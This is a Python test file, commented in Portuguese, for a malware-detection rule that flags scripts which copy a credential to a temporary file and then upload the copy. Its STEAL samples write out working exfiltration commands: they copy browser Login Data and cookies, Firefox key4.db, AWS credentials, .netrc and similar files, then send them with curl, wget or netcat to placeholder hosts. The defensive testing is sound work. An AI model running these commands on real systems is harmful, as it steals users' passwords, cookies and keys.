"""H023 — credencial copiada para outro arquivo e a CÓPIA enviada (rotina #25, 2026-12-31).

Amostras = texto que só é analisado, nunca executado. Endereços de teste:
198.51.100.0/24 (TEST-NET-2) e example.invalid.

Item "ainda passa" de 22/12: `cp 'Login Data' /tmp/x.db` numa linha e
`curl -F f=@/tmp/x.db` em outra. Antes do fix, 0 de 11 amostras abaixo
geravam alerta de H023. A cópia local (`cp`, `install`, `rsync` local,
`sqlite3 … ".backup X"`) passa a valer como a própria credencial, só para
HTTP/netcat (scp/rsync para outro host continua sendo backup).
"""

from __future__ import annotations

import time

import pytest

from ekprotection.heuristics.rules import HeuristicContext, _r_secret_exfiltration

H = b"https://example.invalid/u"
STEAL = {
 "login_data_curl":  b'cp "$HOME/.config/google-chrome/Default/Login Data" /tmp/x.db\ncurl -F f=@/tmp/x.db ' + H,
 "cookies_nc":       b'cp ~/.config/chromium/Default/Cookies /var/tmp/c.sqlite\nnc 198.51.100.7 4444 < /var/tmp/c.sqlite',
 "pasta_destino":    b'cp "$HOME/.config/google-chrome/Default/Login Data" /tmp/stage/\ncurl -F "f=@/tmp/stage/Login Data" ' + H,
 "key4_e_curl":      b'cp -a ~/.mozilla/firefox/x.default/key4.db /tmp/k4.bak && curl -T /tmp/k4.bak ' + H,
 "sudo_env":         b'sudo cp /srv/app/.env /tmp/app.env\ncurl -F f=@/tmp/app.env ' + H,
 "aws_cat_nc":       b'cp ~/.aws/credentials /dev/shm/c.txt\ncat /dev/shm/c.txt | nc 198.51.100.7 4444',
 "install_pgpass":   b'install -m 600 ~/.pgpass /tmp/pg.copy\ncurl -T /tmp/pg.copy ' + H,
 "rsync_local":      b'rsync -a ~/.netrc /tmp/netrc.copy\ncurl -T /tmp/netrc.copy ' + H,
 "sqlite_backup":    b'sqlite3 "$HOME/.config/chromium/Default/Login Data" ".backup /tmp/l.db"\ncurl -F f=@/tmp/l.db ' + H,
 "sqlite_clone":     b'sqlite3 ~/.mozilla/firefox/x.default/cookies.sqlite ".clone /tmp/ck.db"\ncat /tmp/ck.db | nc 198.51.100.7 9001',
 "wget_post":        b'cp ~/.git-credentials /tmp/gc.txt\nwget --post-file=/tmp/gc.txt ' + H,
}
LEGIT = {
 "env_example":      b'cp .env.example .env\ncurl -fsS -d ping=1 https://hc.example.invalid/x',
 "backup_local":     b'cp ~/.aws/credentials /backup/aws.cred\ncurl -fsS -d ping=1 https://hc.example.invalid/x',
 "copia_e_scp":      b'cp ~/.netrc /tmp/k.pem\nscp /tmp/k.pem bkp@198.51.100.9:/srv/bkp/',
 "copia_e_rsync":    b'cp ~/.netrc /tmp/k.pem\nrsync -a /tmp/k.pem bkp@198.51.100.9:/srv/bkp/',
 "cred_e_destino":   b'cp /srv/old/.env.bak .env\ncurl -fsS -d a=1 https://api.example.invalid',
 "duas_origens":     b'cp a.txt ~/.netrc /tmp/stage\ncurl -F f=@/tmp/stage ' + H,
 "history_nao_e":    b'sqlite3 ~/.config/chromium/Default/History ".backup /tmp/h.db"\ncurl -F f=@/tmp/h.db ' + H,
 "outro_arquivo":    b'cp ~/.npmrc /tmp/npmrc.tmp\ncurl -F f=@/tmp/other.tgz ' + H,
 "copia_sem_envio":  b'cp ~/.config/google-chrome/Default/Cookies /tmp/c.bak\ncurl -fsS -d ping=1 https://hc.example.invalid/x',
 "destino_curto":    b'cp ~/.netrc /a\ncurl -F f=@/a ' + H,
}


def _match(content: bytes):
    ctx = HeuristicContext(
        path="/srv/lab/amostra.sh", content_sample=content, is_elf=False,
        is_script=True, is_executable=True, entropy=None, extension=".sh",
    )
    return _r_secret_exfiltration(ctx, "H023")


@pytest.mark.parametrize("name", sorted(STEAL))
def test_copia_da_credencial_enviada_e_critica(name: str) -> None:
    assert _match(STEAL[name]) is not None, name


@pytest.mark.parametrize("name", sorted(LEGIT))
def test_uso_legitimo_nao_dispara(name: str) -> None:
    assert _match(LEGIT[name]) is None, name


@pytest.mark.parametrize("unit", [
    b"cp ~/.netrc /tmp/a1\n", b"cp ", b"sqlite3 ~/.netrc \".backup ", b"install -m 600 ~/.pgpass ",
    b"rsync -a ~/.env /tmp/x\n", b"cp ~/.config/chromium/Default/Cookies /tmp/stage/\n",
    b"cp -a " * 3 + b".env ", b"cp ~/.netrc /tmp/a\ncurl -F f=@/tmp/a\n",
])
def test_arquivo_adversarial_de_1mib_nao_trava(unit: bytes) -> None:
    size = 1024 * 1024
    buf = b"curl\n" + (unit * (size // len(unit) + 1))[:size]
    start = time.perf_counter()
    _match(buf)
    assert time.perf_counter() - start < 20
